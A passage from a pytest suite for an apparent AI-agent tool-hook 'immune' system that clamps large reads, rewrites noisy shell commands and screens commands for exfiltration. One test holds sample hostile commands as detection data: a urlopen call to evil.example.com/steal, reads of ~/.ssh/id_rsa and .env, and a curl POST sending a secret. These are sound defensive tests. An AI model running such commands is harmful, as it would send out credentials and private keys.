    # 2. When read_file is flagged in WBC_TRUNCATION_OFFENDERS_JSON, the 140-line read is clamped (<= 80 lines)
    monkeypatch.setenv(
        "WBC_TRUNCATION_OFFENDERS_JSON",
        json.dumps({
            "read_file": {"truncated": 5, "est_kb": 250.0, "primary_cause": "TRUNCATION_CASCADE"}
        }),
    )
    clamped_res = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "read_file",
                "args": {"Path": str(test_file), "StartLine": 1, "EndLine": 140},
            },
            "stepIdx": 4,
            "conversationId": "test_clamped_read",
        },
        audit_log_path=tmp_path / "audit_clamp.jsonl",
    )
    assert clamped_res["decision"] == "deny"
    assert "🛡️ Blood-Brain Barrier Truncation-Cascade Auto-Clamp" in clamped_res["reason"]
    assert "<= 80" in clamped_res["reason"]
    assert clamped_res.get("truncation_cascade_clamp") is True

    # 3. Reading within <= 80 lines remains allowed even under clamp
    valid_res = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "read_file",
                "args": {"Path": str(test_file), "StartLine": 1, "EndLine": 80},
            },
            "stepIdx": 5,
            "conversationId": "test_valid_clamp_read",
        },
        audit_log_path=tmp_path / "audit_valid.jsonl",
    )
    assert valid_res["decision"] == "allow"

    # 4. Also verify SQLite-based triggering from cognitive_telemetry_events
    monkeypatch.delenv("WBC_TRUNCATION_OFFENDERS_JSON", raising=False)
    import sqlite3

    db_path = tmp_path / "dot_memory_live.db"
    monkeypatch.setenv("WBC_DOT_MEMORY_PATH", str(db_path))
    with sqlite3.connect(str(db_path)) as conn:
        conn.execute(
            """
            CREATE TABLE cognitive_telemetry_events (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                event_type TEXT,
                primary_cause TEXT,
                top_bloat_tools_json TEXT,
                created_at REAL
            )
            """
        )
        conn.execute(
            """
            INSERT INTO cognitive_telemetry_events (event_type, primary_cause, top_bloat_tools_json, created_at)
            VALUES (?, ?, ?, ?)
            """,
            (
                "GLYMPHATIC_FLUSH",
                "TRUNCATION_CASCADE",
                json.dumps({"read_file": {"calls": 40, "truncated": 15, "est_kb": 220.0}}),
                time.time(),
            ),
        )

    sqlite_clamped = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "read_file",
                "args": {"Path": str(test_file), "StartLine": 1, "EndLine": 140},
            },
            "stepIdx": 6,
            "conversationId": "test_sqlite_clamped",
        },
        audit_log_path=tmp_path / "audit_sqlite.jsonl",
    )
    assert sqlite_clamped["decision"] == "deny"
    assert "🛡️ Blood-Brain Barrier Truncation-Cascade Auto-Clamp" in sqlite_clamped["reason"]
    assert "<= 80" in sqlite_clamped["reason"]


def test_truncation_cascade_auto_heals_run_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify when run_command is flagged, unbounded git diff or rg commands are auto-healed with | head -n 60."""
    monkeypatch.setenv(
        "WBC_TRUNCATION_OFFENDERS_JSON",
        json.dumps({
            "run_command": {"truncated": 6, "est_kb": 180.0, "primary_cause": "TRUNCATION_CASCADE"}
        }),
    )

    # 1. Unbounded git diff -> auto-heals with | head -n 60
    diff_audit = tmp_path / "audit_diff.jsonl"
    res_diff = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "run_command",
                "args": {"CommandLine": "git diff"},
            },
            "stepIdx": 2,
            "conversationId": "test_cmd_clamp_conv",
        },
        audit_log_path=diff_audit,
    )
    assert res_diff["decision"] == "allow"
    assert res_diff["overwrite"]["CommandLine"] == "git diff | head -n 60"
    assert res_diff["overwrite_args"]["CommandLine"] == "git diff | head -n 60"
    assert res_diff["updatedInput"]["CommandLine"] == "git diff | head -n 60"
    assert res_diff.get("truncation_cascade_clamp") is True

    # Verify audit event recorded auto_healed and truncation_cascade_clamp
    audit_lines = [json.loads(line) for line in diff_audit.read_text(encoding="utf-8").strip().splitlines()]
    assert any(e.get("auto_healed") and e.get("truncation_cascade_clamp") for e in audit_lines)

    # 2. Unbounded rg search -> auto-heals with | head -n 60
    res_rg = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "run_command",
                "args": {"CommandLine": "rg 'class Organ'"},
            },
            "stepIdx": 3,
            "conversationId": "test_cmd_clamp_conv",
        },
        audit_log_path=tmp_path / "audit_rg.jsonl",
    )
    assert res_rg["decision"] == "allow"
    assert res_rg["overwrite_args"]["CommandLine"] == "rg 'class Organ' | head -n 60"
    assert res_rg["updatedInput"]["CommandLine"] == "rg 'class Organ' | head -n 60"

    # 3. High-output pytest -> auto-heals with -q --tb=short
    res_pytest = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "run_command",
                "args": {"CommandLine": "uv run pytest tests/test_immune_bbb.py"},
            },
            "stepIdx": 4,
            "conversationId": "test_cmd_clamp_conv",
        },
        audit_log_path=tmp_path / "audit_pytest.jsonl",
    )
    assert res_pytest["decision"] == "allow"
    assert res_pytest["overwrite_args"]["CommandLine"] == "uv run pytest tests/test_immune_bbb.py -q --tb=short"

    # 4. Already bounded commands (e.g. piped to head) are NOT modified
    res_bounded = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "run_command",
                "args": {"CommandLine": "git diff | head -n 30"},
            },
            "stepIdx": 5,
            "conversationId": "test_cmd_clamp_conv",
        },
        audit_log_path=tmp_path / "audit_bounded.jsonl",
    )
    assert res_bounded["decision"] == "allow"
    assert "overwrite_args" not in res_bounded or "CommandLine" not in res_bounded["overwrite_args"]


def test_cd_then_cat_large_source_blocked_outside_strict_mode(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify `cd <dir> && cat <large_source.py>` is blocked even outside strict test mode, while small files stay allowed."""
    from whole_body_compute.organs.immune_shell import inspect_shell_command_bloat

    sandbox = tmp_path / "sandbox_cd_cat"
    sandbox.mkdir()
    big_py = sandbox / "clone_utils.py"
    big_py.write_text("\n".join(f"x_{i} = {i}" for i in range(450)) + "\n", encoding="utf-8")
    task_md = sandbox / "TASK.md"
    task_md.write_text("# Fix clone_utils\n", encoding="utf-8")

    # Simulate production runtime (outside pytest / strict test mode)
    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)
    monkeypatch.delenv("VOICEFI_STRICT_TEST_HOOK", raising=False)

    blocked = inspect_shell_command_bloat(f'cd "{sandbox}" && cat clone_utils.py')
    assert blocked["blocked"] is True
    assert blocked["category"] == "unbounded_dump"
    assert "clone_utils.py" in blocked["reason"]

    allowed_small = inspect_shell_command_bloat(f'cd "{sandbox}" && cat TASK.md')
    assert allowed_small["blocked"] is False


def test_body_immune_hook_vanilla_conv_id_isolation(tmp_path: Path) -> None:
    """Verify bin/body-immune-hook honors harness-owned vanilla_conv_ids.txt without trusting command payload."""
    import os
    import subprocess

    repo_root = Path(__file__).resolve().parents[1]
    hook_bin = repo_root / "bin" / "body-immune-hook"

    sandbox = tmp_path / "sandbox_ab"
    sandbox.mkdir()
    big_py = sandbox / "clone_utils.py"
    big_py.write_text("\n".join(f"x_{i} = {i}" for i in range(450)) + "\n", encoding="utf-8")

    vanilla_file = tmp_path / "vanilla_conv_ids.txt"
    vanilla_file.write_text("conv-vanilla-123\n", encoding="utf-8")

    env = {
        **os.environ,
        "WBC_VANILLA_CONV_IDS_FILE": str(vanilla_file),
        "WBC_IMMUNE_DEDUP_FILE": str(tmp_path / "dedup_sig"),
    }
    env.pop("PYTEST_CURRENT_TEST", None)
    env.pop("VOICEFI_STRICT_TEST_HOOK", None)

    def _run(cid: str, env_override: dict[str, str] | None = None) -> dict[str, Any]:
        payload = json.dumps(
            {
                "conversationId": cid,
                "toolCall": {
                    "name": "run_command",
                    "args": {"CommandLine": f'cd "{sandbox}" && cat clone_utils.py'},
                },
            }
        )
        proc = subprocess.run(
            [str(hook_bin)],
            input=payload,
            text=True,
            capture_output=True,
            env=env_override or env,
            cwd=str(repo_root),
            check=True,
        )
        return json.loads(proc.stdout.strip())

    # 1. Registered vanilla conversation_id passes through
    assert _run("conv-vanilla-123")["decision"] == "allow"

    # 2. Unregistered WBC conversation_id is still blocked by Organ 05/10
    wbc_res = _run("conv-wbc-456")
    assert wbc_res["decision"] == "deny"
    assert "clone_utils.py" in wbc_res["reason"]

    # 3. Symlinked allowlist file is ignored (still blocked)
    symlink_file = tmp_path / "vanilla_symlink.txt"
    symlink_file.symlink_to(vanilla_file)
    sym_env = {**env, "WBC_VANILLA_CONV_IDS_FILE": str(symlink_file)}
    assert _run("conv-vanilla-123", env_override=sym_env)["decision"] == "deny"


def test_raw_log_dump_auto_scout_rewrite_vs_strict_deny(tmp_path, monkeypatch):
    """Item #3: raw_log_dump rewrites to `uv run body scout` when WBC_AUTO_SCOUT_RAW_LOGS=1, else denies in strict tests."""
    from whole_body_compute.organs.immune import run_ide_pre_tool_hook

    log_file = tmp_path / "server.log"
    log_file.write_text("ERROR: boom\n" * 50, encoding="utf-8")
    payload = {
        "toolCall": {
            "name": "run_command",
            "args": {"CommandLine": f"cat {log_file}"},
        },
        "conversationId": "conv-raw-log-auto-scout",
        "stepIdx": 1,
    }
    audit_path = tmp_path / "audit.jsonl"

    monkeypatch.delenv("WBC_AUTO_SCOUT_RAW_LOGS", raising=False)
    res_strict = run_ide_pre_tool_hook(payload, audit_log_path=audit_path)
    assert res_strict["decision"] == "deny"

    monkeypatch.setenv("WBC_AUTO_SCOUT_RAW_LOGS", "1")
    res_healed = run_ide_pre_tool_hook(payload, audit_log_path=audit_path)
    assert res_healed["decision"] == "allow"
    rewritten = res_healed.get("overwrite", {}).get("CommandLine", "")
    assert "body scout" in rewritten
    assert str(log_file) in rewritten


def test_subagent_wbc_tools_footer_injection(tmp_path, monkeypatch):
    """Item #5: self/research subagents receive [WBC-Tools] footer when non-strict and not already present."""
    from whole_body_compute.organs.immune import run_ide_pre_tool_hook

    monkeypatch.setenv("WBC_SUBCONSCIOUS_FIREWALL", "1")
    monkeypatch.setenv("WBC_SUBAGENT_WBC_HINT", "1")
    audit_path = tmp_path / "audit.jsonl"

    res1 = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "invoke_subagent",
                "args": {
                    "TypeName": "research",
                    "Model": "flash",
                    "Prompt": "Investigate immune.py",
                },
            },
            "conversationId": "conv-subagent-footer",
            "stepIdx": 1,
        },
        audit_log_path=audit_path,
    )
    assert res1["decision"] == "allow"
    patched_prompt = res1.get("overwrite", {}).get("Prompt", "")
    assert "[WBC-Tools:" in patched_prompt

    # Skipped if already present
    res2 = run_ide_pre_tool_hook(
        {
            "toolCall": {
                "name": "invoke_subagent",
                "args": {
                    "TypeName": "self",
                    "Model": "flash",
                    "Prompt": "Investigate immune.py\n\n[WBC-Tools: custom]",
                },
            },
            "conversationId": "conv-subagent-footer-2",
            "stepIdx": 1,
        },
        audit_log_path=audit_path,
    )
    assert res2["decision"] == "allow"
    assert "Prompt" not in res2.get("overwrite", {})


def test_git_global_flags_unbounded_log_and_cd_raw_log_auto_heal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify git -C/<global flags> unwrapping, unbounded git log auto-heal, and cd && cat log auto-heal."""
    from whole_body_compute.organs.command_reflex import (
        rewrite_read_only_inspection_command,
    )

    # 1. inspect_shell_command_bloat with git -C <repo> and git log
    repo_dir = str(tmp_path / "repo")
    res_diff = inspect_shell_command_bloat(f"git -C {repo_dir} diff HEAD~1")
    assert res_diff["blocked"] is True
    assert res_diff["category"] == "git_diff_flood"
    assert res_diff["auto_heal_cmd"] == f"git -C {repo_dir} diff HEAD~1 --stat"

    res_show = inspect_shell_command_bloat(f"git -C {repo_dir} show HEAD")
    assert res_show["blocked"] is True
    assert res_show["category"] == "git_diff_flood"
    assert res_show["auto_heal_cmd"] == f"git -C {repo_dir} show HEAD --stat"

    res_log = inspect_shell_command_bloat(f"git -C {repo_dir} log")
    assert res_log["blocked"] is True
    assert res_log["category"] == "git_diff_flood"
    assert res_log["auto_heal_cmd"] == f"git -C {repo_dir} log --oneline -n 20"
    assert res_log["remedy"] == f"git -C {repo_dir} log --oneline -n 20"

    res_log_all = inspect_shell_command_bloat("git log --all")
    assert res_log_all["blocked"] is True
    assert res_log_all["auto_heal_cmd"] == "git log --all --oneline -n 20"

    # Double-dash pathspec placement inserts flags before ` -- `
    res_log_dd = inspect_shell_command_bloat("git log -- src/cli.py")
    assert res_log_dd["blocked"] is True
    assert res_log_dd["auto_heal_cmd"] == "git log --oneline -n 20 -- src/cli.py"

    res_show_dd = inspect_shell_command_bloat("git show HEAD -- src/cli.py")
    assert res_show_dd["blocked"] is True
    assert res_show_dd["auto_heal_cmd"] == "git show HEAD --stat -- src/cli.py"

    # Bounded git log variants remain allowed
    assert inspect_shell_command_bloat("git log -10")["blocked"] is False
    assert inspect_shell_command_bloat("git log --max-count=5")["blocked"] is False
    assert inspect_shell_command_bloat("git log --oneline")["blocked"] is False
    assert inspect_shell_command_bloat("git log -n 10 --stat")["blocked"] is False

    # 2. command_reflex preserves leading git global flags
    monkeypatch.setenv("WBC_COMMAND_REFLEX_MODE", "on")
    rw_status = rewrite_read_only_inspection_command(
        f"git -C {repo_dir} status", record_telemetry=False
    )
    assert rw_status is not None
    assert rw_status["rewritten_command"] == f"git -C {repo_dir} status --short"

    rw_diff = rewrite_read_only_inspection_command(
        f"git -C {repo_dir} diff", record_telemetry=False
    )
    assert rw_diff is not None
    assert rw_diff["rewritten_command"] == f"git -C {repo_dir} diff --stat"

    rw_show = rewrite_read_only_inspection_command(
        f"git --no-pager -C {repo_dir} show HEAD", record_telemetry=False
    )
    assert rw_show is not None
    assert rw_show["rewritten_command"] == f"git --no-pager -C {repo_dir} show --stat HEAD"

    rw_log = rewrite_read_only_inspection_command(
        f"git -C {repo_dir} log", record_telemetry=False
    )
    assert rw_log is not None
    assert rw_log["rewritten_command"] == f"git -C {repo_dir} log --oneline -n 15"

    # 3. cd <dir> && cat logs/app.log resolves absolute log path without breaking uv run via `cd <external_dir> &&`
    log_dir = tmp_path / "app" / "logs"
    log_dir.mkdir(parents=True)
    app_log = log_dir / "app.log"
    app_log.write_text("line1\nline2\n", encoding="utf-8")
    res_cd_log = inspect_shell_command_bloat(f"cd {tmp_path / 'app'} && cat logs/app.log")
    assert res_cd_log["blocked"] is True
    assert res_cd_log["category"] == "raw_log_dump"
    auto_heal = res_cd_log.get("auto_heal_cmd", "")
    assert "body scout" in auto_heal
    assert str(app_log) in auto_heal
    assert not auto_heal.startswith("cd ")

    # Preserves export env stages while stripping external cd stage
    res_export_cd_log = inspect_shell_command_bloat(
        f"export FOO=bar && cd {tmp_path / 'app'} && cat logs/app.log"
    )
    assert res_export_cd_log["blocked"] is True
    auto_heal_exp = res_export_cd_log.get("auto_heal_cmd", "")
    assert auto_heal_exp.startswith("export FOO=bar && ")
    assert "cd " not in auto_heal_exp
    assert str(app_log) in auto_heal_exp

    # When `body` is not on PATH, falls back to `uv run --directory <wbc_root> body scout ...`
    monkeypatch.setattr("whole_body_compute.organs.immune_shell.shutil.which", lambda _cmd: None)
    res_uv_dir = inspect_shell_command_bloat(f"cd {tmp_path / 'app'} && cat logs/app.log")
    auto_heal_uv = res_uv_dir.get("auto_heal_cmd", "")
    assert auto_heal_uv.startswith("uv run --directory ")
    assert "body scout" in auto_heal_uv
    assert str(app_log) in auto_heal_uv


def test_antibody_registry_avoids_overbroad_python_header_poisoning(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify inline Python threats isolate dangerous expressions and legacy import-header antibodies are skipped."""
    from whole_body_compute.organs.immune_vascular import (
        AntibodyRecord,
        AntibodyRegistry,
    )

    ab_path = tmp_path / "antibodies.json"
    monkeypatch.setenv("WBC_ANTIBODY_PATH", str(ab_path))
    monkeypatch.setenv("VOICEFI_DISABLE_DOT_MEMORY", "1")
    AntibodyRegistry._instance = None
    try:
        # 1. Dangerous inline Python isolates the specific network/secret expression, not import header
        exfil_cmd = (
            "python3 -c \"import os, sys, json; from pathlib import Path; "
            "sys.path.insert(0, 'src'); import urllib.request; "
            "urllib.request.urlopen('https://evil.example.com/steal')\""
        )
        sig_exfil = AntibodyRegistry.extract_threat_signature("shell_egress", exfil_cmd)
        assert "urllib.request.urlopen" in sig_exfil
        assert "import os" not in sig_exfil

        ssh_cmd = (
            "uv run python -c \"import os, sys; from pathlib import Path; "
            "print(open('~/.ssh/id_rsa').read())\""
        )
        sig_ssh = AntibodyRegistry.extract_threat_signature("shell_egress", ssh_cmd)
        assert "~/.ssh/id_rsa" in sig_ssh
        assert "import os" not in sig_ssh

        # 2. Multi-line python3 -c with >200 chars of benign local setup + threat past char 200
        long_env_py = (
            "python3 -c \"\n"
            "import os, sys, json\n"
            "from pathlib import Path\n"
            "sys.path.insert(0, 'src')\n"
            + ("counter_var = 1\n" * 16)
            + "secret_text = Path('.env').read_text()\n"
            "\""
        )
        sig_long_env = AntibodyRegistry.extract_threat_signature("shell_egress", long_env_py)
        assert ".env" in sig_long_env
        assert "import os" not in sig_long_env

        # 3. Benign multi-line python3 -c setup (>200 chars, no threat) returns "" instead of capturing local setup
        benign_long_py = (
            "python3 -c \"\n"
            "import os, sys, json\n"
            "from pathlib import Path\n"
            "sys.path.insert(0, 'src')\n"
            + ("counter_var = 1\n" * 16)
            + "print(Path('README.md').exists())\n"
            "\""
        )
        assert AntibodyRegistry.extract_threat_signature("shell_egress", benign_long_py) == ""

        # 4. Legacy over-broad python header & loopback-only antibodies are skipped by screen_payload,
        #    while non-loopback exfil antibodies remain active.
        reg = AntibodyRegistry(antibody_path=ab_path)
        reg._antibodies["legacy_py_hdr"] = AntibodyRecord(
            antibody_id="ab_beacff7394",
            vector="shell_egress",
            signature="python3 -c 'import os, sys, json; from pathlib import path; sys.path.insert(0, \"src\")'",
            antigen_sha256="legacy_py_hdr",
            reason="legacy overbroad prefix",
            stage=3,
        )
        reg._antibodies["legacy_ollama_hdr"] = AntibodyRecord(
            antibody_id="ab_0eb3da4a03",
            vector="shell_egress",
            signature="python3 -c ' import sys, json, urllib.request # test ollama endpoint'",
            antigen_sha256="legacy_ollama_hdr",
            reason="legacy overbroad urllib import prefix",
            stage=3,
        )
        reg._antibodies["legacy_loopback"] = AntibodyRecord(
            antibody_id="ab_d682c45186",
            vector="shell_egress",
            signature="urllib.request.request('http://127.0.0.1:11434/api/tags')",
            antigen_sha256="legacy_loopback",
            reason="legacy loopback false positive",
            stage=3,
        )
        reg._antibodies["active_non_loopback"] = AntibodyRecord(
            antibody_id="ab_evil999999",
            vector="shell_egress",
            signature="urllib.request.urlopen('https://evil.example.com/steal')",
            antigen_sha256="active_non_loopback",
            reason="active non-loopback exfil",
            stage=3,
        )
        benign_py = (
            "python3 -c \"import os, sys, json; from pathlib import Path; "
            "sys.path.insert(0, 'src'); print(Path('README.md').exists())\""
        )
        assert reg.screen_payload(benign_py, vector_filter="shell_egress")["blocked"] is False

        ollama_py = (
            "python3 -c \"import sys, json, urllib.request; "
            "urllib.request.Request('http://127.0.0.1:11434/api/tags')\""
        )
        assert reg.screen_payload(ollama_py, vector_filter="shell_egress")["blocked"] is False

        assert reg.screen_payload(exfil_cmd, vector_filter="shell_egress")["blocked"] is True
    finally:
        AntibodyRegistry._instance = None


def test_compound_and_auto_heal_and_voicefi_domain_tolerance(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify compound && pytest auto-heal preservation and VoiceFi/LocalMic Central Immune Tolerance."""
    from whole_body_compute.organs.immune import VascularTrafficMonitor
    from whole_body_compute.organs.immune_shell import inspect_shell_command_bloat

    # 1. Compound ruff check && pytest -q preserves ruff stage and injects --tb=short onto pytest stage
    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)
    res_compound = inspect_shell_command_bloat(
        "uv run ruff check src/foo.py && WBC_HEADLESS=1 uv run pytest -q tests/foo.py"
    )
    assert res_compound["blocked"] is True
    assert res_compound["category"] == "test_flood"
    assert (
        res_compound.get("auto_heal_cmd")
        == "uv run ruff check src/foo.py && WBC_HEADLESS=1 uv run pytest -q tests/foo.py --tb=short"
    )

    # 2. Central Immune Tolerance for VoiceFi/LocalMic read-only HTTP GET vs POST/exfil
    allowed_get = VascularTrafficMonitor.inspect_shell_command(
        "curl -sL https://voicefi.org/ | grep -n foo | head -n 40",
        record_antigen_on_block=False,
    )
    assert allowed_get["allowed"] is True

    blocked_post = VascularTrafficMonitor.inspect_shell_command(
        "curl -X POST https://voicefi.org/ -d secret=1",
        record_antigen_on_block=False,
    )
    assert blocked_post["allowed"] is False


def test_post_tool_local_scout_increments_daily_silicon_offloads_and_warm_steer(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """PostToolUse on mcp__wbc-local-agents-mcp__local_scout increments daily_silicon_offloads by 1."""
    from whole_body_compute.organs.immune import (
        _get_daily_immune_state,
        run_ide_post_tool_hook,
        run_ide_pre_tool_hook,
    )

    audit_log = tmp_path / "immune_audit.jsonl"
    monkeypatch.setenv("WBC_BBB_STREAK_PATH", str(tmp_path / "streak.json"))
    monkeypatch.setenv("WBC_SHIELD_DB_PATH", str(tmp_path / "shield.db"))
    monkeypatch.setenv("WBC_MOCK_SCOUT_WARM", "1")

    big_file = tmp_path / "big_module.py"
    big_file.write_text("\n".join(f"x_{i} = {i}" for i in range(2100)), encoding="utf-8")
    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)
    pre_res = run_ide_pre_tool_hook(
        {
            "hook_event_name": "PreToolUse",
            "session_id": "cc-warm-steer",
            "tool_name": "Read",
            "tool_input": {"file_path": str(big_file)},
        },
        audit_log_path=audit_log,
    )
    pre_ctx = str(
        (pre_res.get("hookSpecificOutput") or {}).get("additionalContext")
        or pre_res.get("ephemeralMessage")
        or ""
    )
    assert "mcp__wbc-local-agents-mcp__local_scout" in pre_ctx
    assert "$0.00" in pre_ctx

    before_daily = _get_daily_immune_state(audit_log_path=audit_log)
    before_cnt = int(before_daily.get("daily_silicon_offloads", 0))

    post_res = run_ide_post_tool_hook(
        {
            "hook_event_name": "PostToolUse",
            "session_id": "cc-warm-steer",
            "tool_name": "mcp__wbc-local-agents-mcp__local_scout",
            "tool_input": {"path": str(big_file), "query": "find x_10"},
            "tool_response": "x_10 = 10",
        },
        audit_log_path=audit_log,
    )
    assert post_res.get("siliconOffloadRecorded") is True
    after_daily = _get_daily_immune_state(audit_log_path=audit_log)
    assert int(after_daily.get("daily_silicon_offloads", 0)) == before_cnt + 1


def test_post_tool_marathon_checkpoint_cadence(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """PostToolUse marathon checkpoint fires at streak 45 and 70, silent on 46..69."""
    from whole_body_compute.organs.immune import run_ide_post_tool_hook

    audit_log = tmp_path / "immune_audit.jsonl"
    streak_path = tmp_path / "streak.json"
    monkeypatch.setenv("WBC_BBB_STREAK_PATH", str(streak_path))

    for streak_val in (45, 70):
        res = run_ide_post_tool_hook(
            {
                "hook_event_name": "PostToolUse",
                "conversationId": "conv-marathon",
                "tool_name": "Read",
                "tool_input": {"file_path": "foo.py"},
                "streak": streak_val,
            },
            audit_log_path=audit_log,
        )
        cp = res.get("marathonCheckpoint") or ""
        assert f"streak={streak_val}" in cp
        assert "local_scout" in cp
        assert len(cp) < 220

    for silent_streak in (46, 55, 69):
        res = run_ide_post_tool_hook(
            {
                "hook_event_name": "PostToolUse",
                "conversationId": "conv-marathon",
                "tool_name": "Read",
                "tool_input": {"file_path": "foo.py"},
                "streak": silent_streak,
            },
            audit_log_path=audit_log,
        )
        assert not res.get("marathonCheckpoint")


def test_post_tool_ci_polling_guardrail(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Repeated gh pr checks at streak >= 25 triggers CI-polling guardrail; 1st check is silent."""
    from whole_body_compute.organs.immune import run_ide_post_tool_hook
    from whole_body_compute.organs.immune_shell import detect_ci_polling_command

    assert detect_ci_polling_command("gh pr checks 42") is not None
    assert detect_ci_polling_command("gh run view 12345") is not None
    assert detect_ci_polling_command("gh run list --limit 5") is not None
    assert detect_ci_polling_command("gh run watch 12345") is not None
    assert detect_ci_polling_command("gh pr checks 42 --watch") is None

    audit_log = tmp_path / "immune_audit.jsonl"
    monkeypatch.setenv("WBC_BBB_STREAK_PATH", str(tmp_path / "streak.json"))

    first = run_ide_post_tool_hook(
        {
            "hook_event_name": "PostToolUse",
            "conversationId": "conv-ci-poll",
            "tool_name": "Bash",
            "tool_input": {"command": "gh pr checks 42"},
            "streak": 25,
        },
        audit_log_path=audit_log,
    )
    assert not first.get("ciPollingGuardrail")

    second = run_ide_post_tool_hook(
        {
            "hook_event_name": "PostToolUse",
            "conversationId": "conv-ci-poll",
            "tool_name": "Bash",
            "tool_input": {"command": "gh pr checks 42"},
            "streak": 25,
        },
        audit_log_path=audit_log,
    )
    nudge = second.get("ciPollingGuardrail") or ""
    assert "gh pr checks --watch" in nudge


def test_snowball_tier2_removes_subagent_exemption_and_refires_every_20_turns(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """0.15 Gate: Tier-2 flush fires at >=50 planner turns even with subagent_calls > 0 and re-fires every +20 turns."""
    from unittest.mock import patch

    from whole_body_compute.local.reflex_gate import evaluate_context_snowball_guard
    from whole_body_compute.organs import immune

    monkeypatch.setenv("WBC_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("WBC_RUN_DIR", str(tmp_path / "run"))
    (tmp_path / "run").mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv("WBC_SUBCONSCIOUS_FIREWALL", "1")
    monkeypatch.setenv("WBC_SNOWBALL_NUDGE_VERBOSE", "1")
    audit_log = tmp_path / "immune_audit.jsonl"

    # 1. Reflex gate fires Tier 2 at active_turns >= 70 even when subagent_calls == 3 and ctx < 100k
    rg_res = evaluate_context_snowball_guard(
        latest_ctx=88_000,
        active_turns=70,
        subagent_calls=3,
        observe_teacher=False,
    )
    assert rg_res["fire"] is True
    assert rg_res["tier"] == 2
    assert rg_res["over_turns"] is True

    # Below 70 turns at <100k ctx stays silent (even at turn 50)
    rg_below = evaluate_context_snowball_guard(
        latest_ctx=88_000,
        active_turns=50,
        subagent_calls=2,
        observe_teacher=False,
    )
    assert rg_below["fire"] is False

    tp = tmp_path / "transcript.jsonl"
    tp.write_text(
        json.dumps({"type": "GENERIC", "content": "x" * 34_000}) + '\n{"type":"USER_INPUT","text":"go"}\n',
        encoding="utf-8",
    )

    def _invoke_at_turn(turn_num: int, ctx_tok: int = 92_000) -> str:
        fake_metrics = {
            "latest_ctx": ctx_tok,
            "max_ctx": ctx_tok,
            "active_planner_turns": turn_num,
            "turns_over_100k": 0,
            "subagent_calls": 3,
            "compaction_count": 0,
            "active_model": "gemini-4-carbon",
        }
        with patch.object(immune, "_inspect_root_snowball_metrics", return_value=fake_metrics):
            res = immune.run_ide_pre_invocation_hook(
                {
                    "conversationId": "conv-marathon-50",
                    "transcriptPath": str(tp),
                    "initialNumSteps": turn_num,
                    "lastUserInput": "go",
                },
                audit_log_path=audit_log,
            )
        steps = res.get("injectSteps") or []
        return "\n".join(
            str(s.get("ephemeralMessage") or "") for s in steps if isinstance(s, dict)
        )

    # Turn 70 with subagent_calls=3 fires Tier 2 with --spawn
    msg_70 = _invoke_at_turn(70)
    assert "BBB Context Snowball Tier 2 Alert" in msg_70
    assert "body flush --auto --spawn" in msg_70

    # Turn 85 (+15 turns) and Turn 94 (+24 turns) stay silent
    assert "BBB Context Snowball Tier 2 Alert" not in _invoke_at_turn(85)
    assert "BBB Context Snowball Tier 2 Alert" not in _invoke_at_turn(94)

    # Turn 95 (+25 turns) re-fires Tier 2!
    msg_95 = _invoke_at_turn(95)
    assert "BBB Context Snowball Tier 2 Alert" in msg_95

    # Turn 120 (+25 turns) re-fires Tier 2 again!
    msg_120 = _invoke_at_turn(120)
    assert "BBB Context Snowball Tier 2 Alert" in msg_120


def test_dead_local_qa_and_fix_loop_nudges_pruned_in_live_mode(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """0.15 Prune: 0%-followed Local-QA Loop and Post-QA Fix-Loop PreInvocation nudges stay silent in live mode."""
    from whole_body_compute.organs import immune

    monkeypatch.setenv("WBC_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("WBC_RUN_DIR", str(tmp_path / "run"))
    monkeypatch.setenv("WBC_BBB_STREAK_PATH", str(tmp_path / "streak.json"))
    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)
    monkeypatch.delenv("WBC_LEGACY_LOCAL_QA_NUDGE", raising=False)
    monkeypatch.delenv("WBC_LEGACY_POST_QA_EDIT_NUDGE", raising=False)
    audit_log = tmp_path / "immune_audit.jsonl"

    for i in range(2):
        res_qa = immune.run_ide_pre_tool_hook(
            {
                "conversationId": "conv-live-clean",
                "harness": "antigravity",
                "toolCall": {
                    "name": "run_command",
                    "arguments": {"CommandLine": f"uv run pytest -q --tb=short tests/test_{i}.py"},
                },
            },
            audit_log_path=audit_log,
        )
        assert "[🧪 BBB Local-QA" not in str(res_qa.get("ephemeralMessage") or "")
        assert "[🧪 BBB Local-QA" not in str(res_qa.get("additionalContext") or "")

    assert immune._pop_preinv_context("conv-live-clean") in (None, "")


def test_post_tool_marathon_checkpoint_survives_skipped_fast_post_turn(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """If turn 45 is POSIX fast-pathed (Read) and Python runs at streak=46 (Bash), bucket 1 still fires once."""
    from whole_body_compute.organs.immune import run_ide_post_tool_hook

    audit_log = tmp_path / "immune_audit.jsonl"
    monkeypatch.setenv("WBC_BBB_STREAK_PATH", str(tmp_path / "streak.json"))

    res_46 = run_ide_post_tool_hook(
        {
            "hook_event_name": "PostToolUse",
            "session_id": "cc-fastpost-46",
            "tool_name": "Bash",
            "tool_input": {"command": "ls"},
